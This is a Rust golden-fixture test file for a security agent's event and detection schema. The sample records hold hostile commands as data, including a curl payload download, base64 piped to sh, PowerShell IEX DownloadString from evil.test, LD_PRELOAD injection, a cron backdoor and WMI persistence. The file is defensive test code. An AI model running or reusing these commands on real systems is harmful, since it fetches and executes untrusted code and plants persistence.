//! Golden-fixture tests: the serialized form of every event type is pinned by the
//! files under `tests/fixtures/v<N>/`, where `<N>` is the current
//! [`schema::SCHEMA_VERSION`]. A failure here means a serialization-visible schema change — that is a
//! `SCHEMA_VERSION` bump and a new fixture directory, never an edit to these
//! files (see crate docs). Old versions are never deleted either: see
//! `tests/v1_compat.rs` for the matching backward-compatibility check against
//! `tests/fixtures/v1/`.

use std::net::IpAddr;

use schema::{
    AmsiContentEvent, AssemblyLoadEvent, AuthEvent, AuthKind, AuthOutcome, BitsJobEvent,
    BitsJobState, BpfEvent, CapSetEvent, ConnectEvent, DefenderEvent, DefenderEventKind,
    DnsQueryEvent, Event, EventMeta, ExecEvent, FileChmodEvent, FileChownEvent, FileDeleteEvent,
    FileLinkEvent, FileOpenEvent, FileQuarantineEvent, FileRemovexattrEvent, FileRenameEvent,
    FileSetTimeEvent, FileSetxattrEvent, FileWriteEvent, GatekeeperVerdictEvent, HttpClientCount,
    HttpEvidence, HttpRequestEvent, HttpSignature, HttpSummaryEvent, IdentityChangeEvent,
    IdentityChangeKind, ImageLoadEvent, KerberosDelegationFailureEvent,
    KerberosDelegationFailureKind, KernelModuleAction, KernelModuleEvent, LdapSearchEvent,
    LinkKind, ListenPortEvent, LogClearedEvent, MemfdCreateEvent, MountEvent, NamespaceEvent,
    NamespaceSyscall, NetworkFlowEvent, NtlmAuthEvent, NtlmDirection, POLICY_MECHANISM_SELINUX,
    PackageChangeEvent, PackageChangeKind, PolicyDenialEvent, PrctlEvent, ProcessAccessEvent,
    ProcessVmReadEvent, ProcessVmWriteEvent, PtraceEvent, RawVolumeOpenEvent, ReadlineInputEvent,
    RegistryKey, RegistrySetEvent, RemoteThreadEvent, RlimitEvent, ScriptBlockEvent, SessionEvent,
    SessionState, ShellType, SignalEvent, SmbConnectEvent, SocketAcceptEvent, SocketBindEvent,
    SocketCreateEvent, SocketListenEvent, TccDecisionEvent, TlsCaptureEvent, TlsDirection,
    TlsLibraryType, UdpRecvEvent, UdpSendEvent, UnitStopEvent, User, WmiActivityEvent,
    WmiBindingEvent, XpcConnectEvent,
    detection::{Detection, DetectionSource, IocKind, ScoreAttribution, Severity},
};

fn fixture(name: &str) -> serde_json::Value {
    let path = format!(
        "{}/tests/fixtures/v{}/{name}.json",
        env!("CARGO_MANIFEST_DIR"),
        schema::SCHEMA_VERSION,
    );
    serde_json::from_str(&std::fs::read_to_string(&path).expect(&path)).expect(&path)
}

/// Serialize `event`, compare against the fixture, and check the round trip.
fn assert_golden(event: &Event, name: &str) {
    let serialized = serde_json::to_value(event).unwrap();
    assert_eq!(serialized, fixture(name), "fixture mismatch: {name}");
    let back: Event = serde_json::from_value(serialized).unwrap();
    assert_eq!(&back, event, "round trip mismatch: {name}");
}

#[test]
fn exec_unix_golden() {
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "bash".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/usr/bin/curl".into(),
            cmdline: "curl -fsSL https://example.test/payload.sh -o /tmp/payload.sh".into(),
            argv: [
                "curl",
                "-fsSL",
                "https://example.test/payload.sh",
                "-o",
                "/tmp/payload.sh",
            ]
            .map(String::from)
            .into(),
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec",
    );
}

#[test]
fn exec_image_realpath_golden() {
    // A virtualenv's interpreter: the exec reports the symlink under the user's directory,
    // the kernel's `/proc/<pid>/exe` resolves it to the system interpreter.
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 5151,
                ppid: 5100,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "python".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/home/dev/venv/bin/python".into(),
            cmdline: "/home/dev/venv/bin/python -m pip install requests".into(),
            argv: [
                "/home/dev/venv/bin/python",
                "-m",
                "pip",
                "install",
                "requests",
            ]
            .map(String::from)
            .into(),
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: Some("/usr/bin/python3.11".into()),
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_image_realpath",
    );
}

#[test]
fn exec_parent_cmdline_golden() {
    // A shell spawned by a Tomcat: the parent's image is only `java`, its command line is
    // what says Tomcat (Sigma's `ParentCommandLine`).
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 5120,
                ppid: 812,
                user: User::Unix { uid: 997, gid: 997 },
                timestamp_ns: 1_756_900_009_000_000_000,
                comm: "sh".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/usr/bin/dash".into(),
            cmdline: "sh -c id".into(),
            argv: ["sh", "-c", "id"].map(String::from).into(),
            parent_comm: Some("java".into()),
            spoofed_parent_pid: None,
            parent_image_path: Some("/usr/lib/jvm/java-17-openjdk-amd64/bin/java".into()),
            parent_cmdline: Some(
                "/usr/lib/jvm/java-17-openjdk-amd64/bin/java -Dcatalina.base=/var/lib/tomcat9 \
                 org.apache.catalina.startup.Bootstrap start"
                    .into(),
            ),
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_parent_cmdline",
    );
}

#[test]
fn exec_cmdline_truncated_golden() {
    // A sensor cut argv to ARGV_CAPTURE_BUDGET at capture (#1112); the flag only
    // appears on the wire when set.
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "sh".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/bin/sh".into(),
            cmdline: "sh -c echo QUFB".into(),
            argv: ["sh", "-c", "echo QUFB"].map(String::from).into(),
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: true,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_cmdline_truncated",
    );
}

#[test]
fn exec_argv_omitted_bytes_golden() {
    // v68 (https://github.com/synthaea-lab/agent/issues/48): the Linux exec probe read a head and a
    // tail window and
    // says how many bytes lay between them; the field only appears when known.
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "sh".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/bin/sh".into(),
            cmdline: "sh -c AAAA ; run".into(),
            argv: ["sh", "-c", "AAAA", "; run"].map(String::from).into(),
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: true,
            argv_omitted_bytes: Some(2048),
            env_security: Vec::new(),
        }),
        "exec_argv_omitted_bytes",
    );
}

#[test]
fn exec_process_generation_golden() {
    // The incarnation stamps of the process and of its parent (issue #519): opaque,
    // meaningful only as equality between two events with the same pid.
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_000_123_456_789,
                comm: "sed".into(),
                container: None,
                process_generation: Some(8_359_142_001_234),
                parent_process_generation: Some(9_223_372_036_854_840_000),
            },
            image_path: "/usr/bin/sed".into(),
            cmdline: "sed -i s/a/b/ notes.txt".into(),
            argv: ["sed", "-i", "s/a/b/", "notes.txt"]
                .map(String::from)
                .into(),
            parent_comm: Some("bash".into()),
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_process_generation",
    );
}

#[test]
fn exec_ld_preload_golden() {
    // #363: the loader-hijack allowlist capture, present on the wire only when the
    // sensor actually found one of the five security-relevant names in the process's
    // environment at exec time.
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 9001,
                ppid: 1,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_007_000_000_000,
                comm: "ls".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/usr/bin/ls".into(),
            cmdline: "ls -la".into(),
            argv: ["ls", "-la"].map(String::from).into(),
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: vec![("LD_PRELOAD".into(), "/tmp/evil.so".into())],
        }),
        "exec_ld_preload",
    );
}

#[test]
fn exec_windows_golden() {
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 5120,
                ppid: 620,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-512".into(),
                    integrity_level: Some(0x3000),
                },
                timestamp_ns: 1_756_900_001_000_000_000,
                comm: "powershell.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
            cmdline: "powershell.exe -NoProfile -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQA".into(),
            argv: vec![],
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_windows",
    );
}

#[test]
fn exec_windows_image_file_id_golden() {
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 5120,
                ppid: 620,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-512".into(),
                    integrity_level: Some(0x3000),
                },
                timestamp_ns: 1_756_900_001_000_000_000,
                comm: "powershell.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
            cmdline: "powershell.exe -NoProfile -EncodedCommand JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQA".into(),
            argv: vec![],
            parent_comm: None,
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: Some("00000000a1b2c3d4:0000000000000000000300000000beef".into()),
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_image_file_id",
    );
}

#[test]
fn exec_lineage_golden() {
    // Parent lineage captured at exec time (Word spawning cmd — the classic
    // parent→child transition that lineage features exist to make expensive to fake).
    assert_golden(
        &Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 6100,
                ppid: 4988,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-1001".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_756_900_004_000_000_000,
                comm: "cmd.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: r"C:\Windows\System32\cmd.exe".into(),
            cmdline: "cmd.exe /c whoami".into(),
            argv: vec![],
            parent_comm: Some("winword.exe".into()),
            spoofed_parent_pid: None,
            parent_image_path: Some(
                r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE".into(),
            ),
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        }),
        "exec_lineage",
    );
}

#[test]
fn detection_ml_golden() {
    // An ML detection is never a bare score: registry identity + attributions travel
    // with it (docs/detection/ml.md, "Explanations at detection time").
    let detection = Detection {
        timestamp_ns: 1_756_900_005_000_000_000,
        severity: Severity::High,
        title: "T0 cmdline anomaly".into(),
        source: DetectionSource::Ml {
            tier: 0,
            model_id: "t0-cmdline-linux".into(),
            model_version: "2026.09.0".into(),
        },
        score: Some(0.91),
        techniques: Vec::new(),
        attributions: vec![
            ScoreAttribution {
                feature: "entropy".into(),
                value: 5.83,
                contribution: 0.41,
            },
            ScoreAttribution {
                feature: "max_token_length".into(),
                value: 812.0,
                contribution: 0.27,
            },
        ],
        events: vec![Event::Exec(ExecEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix {
                    uid: 1000,
                    gid: 1000,
                },
                timestamp_ns: 1_756_900_004_123_456_789,
                comm: "bash".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: "/usr/bin/python3".into(),
            cmdline: "python3 -c print(1)".into(),
            argv: ["python3", "-c", "print(1)"].map(String::from).into(),
            parent_comm: Some("bash".into()),
            spoofed_parent_pid: None,
            parent_image_path: None,
            parent_cmdline: None,
            sha256: None,
            signature: None,
            original_file_name: None,
            company_name: None,
            file_description: None,
            product_name: None,
            image_file_id: None,
            image_realpath: None,
            cmdline_truncated: false,
            argv_omitted_bytes: None,
            env_security: Vec::new(),
        })],
    };
    let serialized = serde_json::to_value(&detection).unwrap();
    assert_eq!(serialized, fixture("detection_ml"), "fixture mismatch");
    let back: Detection = serde_json::from_value(serialized).unwrap();
    assert_eq!(back, detection, "round trip mismatch");
}

/// Minimal exec event shared by the four engine-source golden tests below — same
/// triggering activity, different engine verdict on it.
fn sample_exec_event() -> Event {
    Event::Exec(ExecEvent {
        meta: EventMeta {
            pid: 4242,
            ppid: 1337,
            user: User::Unix {
                uid: 1000,
                gid: 1000,
            },
            timestamp_ns: 1_756_900_004_123_456_789,
            comm: "bash".into(),
            container: None,
            process_generation: None,
            parent_process_generation: None,
        },
        image_path: "/bin/bash".into(),
        cmdline: "bash -c echo cGF5bG9hZAo= | base64 -d | sh".into(),
        argv: ["bash", "-c", "echo cGF5bG9hZAo= | base64 -d | sh"]
            .map(String::from)
            .into(),
        parent_comm: Some("sshd".into()),
        spoofed_parent_pid: None,
        parent_image_path: None,
        parent_cmdline: None,
        sha256: None,
        signature: None,
        original_file_name: None,
        company_name: None,
        file_description: None,
        product_name: None,
        image_file_id: None,
        image_realpath: None,
        cmdline_truncated: false,
        argv_omitted_bytes: None,
        env_security: Vec::new(),
    })
}

/// Issue #74: every engine populates `Detection.techniques` as structured data, not
/// just a string embedded in a title/message.
#[test]
fn detection_rule_golden() {
    let detection = Detection {
        timestamp_ns: 1_756_900_005_000_000_000,
        severity: Severity::High,
        title: "Base64-encoded command piped to a shell".into(),
        source: DetectionSource::Rule {
            rule_id: "base64_pipe_shell".into(),
        },
        score: None,
        techniques: vec!["T1027".into(), "T1059.004".into()],
        attributions: Vec::new(),
        events: vec![sample_exec_event()],
    };
    let serialized = serde_json::to_value(&detection).unwrap();
    assert_eq!(serialized, fixture("detection_rule"), "fixture mismatch");
    let back: Detection = serde_json::from_value(serialized).unwrap();
    assert_eq!(back, detection, "round trip mismatch");
}

#[test]
fn detection_sigma_golden() {
    let detection = Detection {
        timestamp_ns: 1_756_900_005_000_000_000,
        severity: Severity::High,
        title: "Base64-encoded command piped to a shell".into(),
        source: DetectionSource::Sigma {
            rule_id: "Base64-encoded command piped to a shell".into(),
        },
        score: None,
        techniques: vec!["T1027".into(), "T1059.004".into()],
        attributions: Vec::new(),
        events: vec![sample_exec_event()],
    };
    let serialized = serde_json::to_value(&detection).unwrap();
    assert_eq!(serialized, fixture("detection_sigma"), "fixture mismatch");
    let back: Detection = serde_json::from_value(serialized).unwrap();
    assert_eq!(back, detection, "round trip mismatch");
}

#[test]
fn detection_ioc_golden() {
    // v52 (#60): a SHA-256 indicator from a signed feed matched on exec.
    let detection = Detection {
        timestamp_ns: 1_756_900_006_000_000_000,
        severity: Severity::High,
        title: "Known-bad file hash".into(),
        source: DetectionSource::Ioc {
            kind: IocKind::Sha256,
            indicator: "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f".into(),
            feed: "abuse.ch-malwarebazaar".into(),
            feed_version: "2026.10.26-1".into(),
            reference: Some("https://bazaar.abuse.ch/sample/275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f/".into()),
        },
        score: None,
        techniques: vec!["T1204.002".into()],
        attributions: Vec::new(),
        events: vec![sample_exec_event()],
    };
    let serialized = serde_json::to_value(&detection).unwrap();
    assert_eq!(serialized, fixture("detection_ioc"), "fixture mismatch");
    let back: Detection = serde_json::from_value(serialized).unwrap();
    assert_eq!(back, detection, "round trip mismatch");
}

#[test]
fn detection_ioc_without_reference_omits_the_field() {
    let detection = Detection {
        timestamp_ns: 1_756_900_007_000_000_000,
        severity: Severity::High,
        title: "Known-bad address".into(),
        source: DetectionSource::Ioc {
            kind: IocKind::Ip,
            indicator: "203.0.113.7".into(),
            feed: "internal-blocklist".into(),
            feed_version: "7".into(),
            reference: None,
        },
        score: None,
        techniques: vec!["T1071".into()],
        attributions: Vec::new(),
        events: vec![sample_exec_event()],
    };
    let serialized = serde_json::to_value(&detection).unwrap();
    assert_eq!(serialized, fixture("detection_ioc_ip"), "fixture mismatch");
    let back: Detection = serde_json::from_value(serialized).unwrap();
    assert_eq!(back, detection, "round trip mismatch");
}

#[test]
fn detection_yara_golden() {
    let detection = Detection {
        timestamp_ns: 1_756_900_005_000_000_000,
        severity: Severity::Low,
        title: "synthaea_lab_payload".into(),
        source: DetectionSource::Yara {
            rule_name: "synthaea_lab_payload".into(),
        },
        score: None,
        techniques: vec!["T1105".into()],
        attributions: Vec::new(),
        events: vec![sample_exec_event()],
    };
    let serialized = serde_json::to_value(&detection).unwrap();
    assert_eq!(serialized, fixture("detection_yara"), "fixture mismatch");
    let back: Detection = serde_json::from_value(serialized).unwrap();
    assert_eq!(back, detection, "round trip mismatch");
}

#[test]
fn detection_correlator_golden() {
    let detection = Detection {
        timestamp_ns: 1_756_900_005_000_000_000,
        severity: Severity::Critical,
        title: "Encoded execution followed by outbound beacon".into(),
        source: DetectionSource::Correlator {
            case_id: "case-0f2a".into(),
        },
        score: Some(0.87),
        techniques: vec!["T1059".into(), "T1071".into()],
        attributions: Vec::new(),
        events: vec![sample_exec_event()],
    };
    let serialized = serde_json::to_value(&detection).unwrap();
    assert_eq!(
        serialized,
        fixture("detection_correlator"),
        "fixture mismatch"
    );
    let back: Detection = serde_json::from_value(serialized).unwrap();
    assert_eq!(back, detection, "round trip mismatch");
}

#[test]
fn file_open_golden() {
    assert_golden(
        &Event::FileOpen(FileOpenEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unix { uid: 0, gid: 0 },
                timestamp_ns: 1_756_900_002_000_000_000,
                comm: "cron".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            path: "/etc/cron.d/backdoor".into(),
            flags: 0o1101, // O_WRONLY | O_CREAT | O_TRUNC
        }),
        "file_open",
    );
}

#[test]
fn dns_query_golden() {
    assert_golden(
        &Event::DnsQuery(DnsQueryEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Unknown,
                timestamp_ns: 1_756_900_010_000_000_000,
                comm: "chrome-update.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            query: "beacon.example.test".into(),
            qtype: 1,
            result: Some("172.67.143.127".into()),
            results: vec!["172.67.143.127".into(), "2001:db8::1".into()],
            results_truncated: true,
            status: 0,
        }),
        "dns_query",
    );
}

#[test]
fn dns_query_v44_fixture_deserializes_with_empty_answer_set() {
    let old_event: Event = serde_json::from_str(include_str!("fixtures/v44/dns_query.json"))
        .expect("v44 DNS fixture remains readable");
    let Event::DnsQuery(event) = old_event else {
        panic!("fixture must deserialize as a DNS query")
    };
    assert!(event.results.is_empty());
    assert!(!event.results_truncated);
}

#[test]
fn wmi_activity_golden() {
    // EID 24 — method invocation (Win32_Process.Create → T1047 process spawn via WMI).
    assert_golden(
        &Event::WmiActivity(WmiActivityEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Windows {
                    sid: "S-1-5-18".into(),
                    integrity_level: Some(0x4000),
                },
                timestamp_ns: 1_756_900_050_000_000_000,
                comm: "wmic.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            namespace: r"ROOT\CIMv2".into(),
            query: None,
            method: Some("Win32_Process.Create".into()),
        }),
        "wmi_activity",
    );
}

#[test]
fn wmi_binding_golden() {
    // v75: a permanent subscription whose consumer runs a program every minute (T1546.003).
    // The record names the WMI service, not the client that created the binding.
    assert_golden(
        &Event::WmiBinding(WmiBindingEvent {
            meta: EventMeta {
                pid: 3472,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-18".into(),
                    integrity_level: Some(0x4000),
                },
                timestamp_ns: 1_796_990_036_000_000_000,
                comm: "svchost.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            namespace: "//./root/subscription".into(),
            filter_name: "Updater".into(),
            consumer_class: "CommandLineEventConsumer".into(),
            consumer_name: "Updater".into(),
            filter_query: Some(
                "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA \
                 'Win32_PerfFormattedData_PerfOS_System'"
                    .into(),
            ),
            consumer_action: Some(r"C:\Users\Public\update.exe".into()),
        }),
        "wmi_binding",
    );
}

#[test]
fn ntlm_auth_golden() {
    assert_golden(
        &Event::NtlmAuth(NtlmAuthEvent {
            meta: EventMeta {
                pid: 4,
                ppid: 0,
                user: User::Unknown,
                timestamp_ns: 1_759_405_827_000_000_000,
                comm: "System".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            direction: NtlmDirection::Outgoing,
            user: "synlabnobody".into(),
            target: "cifs/127.0.0.1".into(),
            remote_address: Some("127.0.0.1".parse().unwrap()),
            ntlm_version: "NTLMv2".into(),
            status: None,
        }),
        "ntlm_auth",
    );
}

#[test]
fn log_cleared_golden() {
    assert_golden(
        &Event::LogCleared(LogClearedEvent {
            meta: EventMeta {
                pid: 1612,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-1001".into(),
                    integrity_level: None,
                },
                timestamp_ns: 1_760_520_000_000_000_000,
                comm: String::new(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            channel: "Security".into(),
            subject_user: r"LAB\analyst".into(),
            subject_logon_id: Some("0x4d2c1".into()),
            backup_path: None,
        }),
        "log_cleared",
    );
}

#[test]
fn kerberos_delegation_failure_golden() {
    assert_golden(
        &Event::KerberosDelegationFailure(KerberosDelegationFailureEvent {
            meta: EventMeta {
                pid: 4120,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-500".into(),
                    integrity_level: None,
                },
                timestamp_ns: 1_761_220_000_000_000_000,
                comm: "fileserver.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            kind: KerberosDelegationFailureKind::UnconstrainedDelegationDenied,
            target_server: "cifs/dc01.lab.internal".into(),
            target_user: "analyst".into(),
            target_domain: "LAB".into(),
            caller_user: "svc_fileserver".into(),
            caller_domain: "LAB".into(),
        }),
        "kerberos_delegation_failure",
    );
}

#[test]
fn log_cleared_with_backup_golden() {
    assert_golden(
        &Event::LogCleared(LogClearedEvent {
            meta: EventMeta {
                pid: 1612,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-1001".into(),
                    integrity_level: None,
                },
                timestamp_ns: 1_760_520_001_000_000_000,
                comm: String::new(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            channel: "Microsoft-Windows-PowerShell/Operational".into(),
            subject_user: r"LAB\analyst".into(),
            subject_logon_id: None,
            backup_path: Some(r"C:\Users\analyst\ps.evtx".into()),
        }),
        "log_cleared_backup",
    );
}

#[test]
fn ldap_search_golden() {
    assert_golden(
        &Event::LdapSearch(LdapSearchEvent {
            meta: EventMeta {
                pid: 3740,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-1001".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_759_396_502_000_000_000,
                comm: "powershell.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            filter: "(&(samAccountType=805306368)(servicePrincipalName=*))".into(),
            base_dn: "DC=lab,DC=local".into(),
            scope: 2,
            attributes: vec!["sAMAccountName".into(), "servicePrincipalName".into()],
        }),
        "ldap_search",
    );
}

#[test]
fn defender_remediation_golden() {
    assert_golden(
        &Event::Defender(DefenderEvent {
            meta: defender_meta(),
            kind: DefenderEventKind::Remediation,
            detection_id: Some("{3F813A68-3FA3-456D-8818-54AB191C87B3}".into()),
            threat_name: Some("HackTool:Win32/Mimikatz.I".into()),
            severity_id: Some(4),
            category_id: Some(34),
            action_id: Some(3),
            path: Some(r"file:_C:\Users\Public\tool.exe".into()),
            process_name: None,
            user: Some(r"LAB\alice".into()),
            setting: None,
            old_value: None,
            new_value: None,
        }),
        "defender_remediation",
    );
}

#[test]
fn defender_config_changed_golden() {
    assert_golden(
        &Event::Defender(DefenderEvent {
            meta: defender_meta(),
            kind: DefenderEventKind::ConfigChanged,
            detection_id: None,
            threat_name: None,
            severity_id: None,
            category_id: None,
            action_id: None,
            path: None,
            process_name: None,
            user: None,
            setting: Some(
                r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\Users\Public".into(),
            ),
            old_value: None,
            new_value: Some("0x0".into()),
        }),
        "defender_config_changed",
    );
}

/// No actor: Defender does not say which process a verdict or a setting
/// change belongs to.
fn defender_meta() -> EventMeta {
    EventMeta {
        pid: 0,
        ppid: 0,
        user: User::Unknown,
        timestamp_ns: 1_759_400_000_000_000_000,
        comm: String::new(),
        container: None,
        process_generation: None,
        parent_process_generation: None,
    }
}

#[test]
fn amsi_content_golden() {
    assert_golden(
        &Event::AmsiContent(AmsiContentEvent {
            meta: EventMeta {
                pid: 6144,
                ppid: 0,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-1001".into(),
                    integrity_level: Some(0x2000),
                },
                timestamp_ns: 1_759_300_000_000_000_000,
                comm: "powershell.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            session: 63_544,
            app_name:
                r"PowerShell_C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe_10.0.26100.1"
                    .into(),
            content_name: None,
            content_size: 154,
            original_size: 154,
            text: Some(
                "IEX (New-Object Net.WebClient).DownloadString('http://evil.test/p.ps1')".into(),
            ),
            text_truncated: false,
            content_hash: "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08".into(),
            scan_result: 1,
        }),
        "amsi_content",
    );
}

#[test]
fn script_block_golden() {
    assert_golden(
        &Event::ScriptBlock(ScriptBlockEvent {
            meta: EventMeta {
                pid: 5120,
                ppid: 620,
                user: User::Windows {
                    sid: "S-1-5-21-1004336348-1177238915-682003330-512".into(),
                    integrity_level: Some(0x3000),
                },
                timestamp_ns: 1_756_900_040_000_000_000,
                comm: "powershell.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            script_block_id: "a1b2c3d4-e5f6-7890-abcd-ef1234567890".into(),
            path: None,
            text: "IEX (New-Object Net.WebClient).DownloadString('http://evil.test/payload.ps1')"
                .into(),
            message_number: 1,
            message_total: 1,
        }),
        "script_block",
    );
}

#[test]
fn image_load_golden() {
    assert_golden(
        &Event::ImageLoad(ImageLoadEvent {
            meta: EventMeta {
                pid: 4242,
                ppid: 1337,
                user: User::Windows {
                    sid: "S-1-5-18".into(),
                    integrity_level: Some(0x4000),
                },
                timestamp_ns: 1_756_900_030_000_000_000,
                comm: "powershell.exe".into(),
                container: None,
                process_generation: None,
                parent_process_generation: None,
            },
            image_path: r"C:\Windows\System32\amsi.dll".into(),
        }),
        "image_load",
    );
}

#[test]
fn remote_thread_golden() {
    // v67 (https://github.com/synthaea-lab/agent/issues/41): a thread started in another process, from Kernel-Process EID 3.
    // v71: the creator's full image.
    assert_golden(
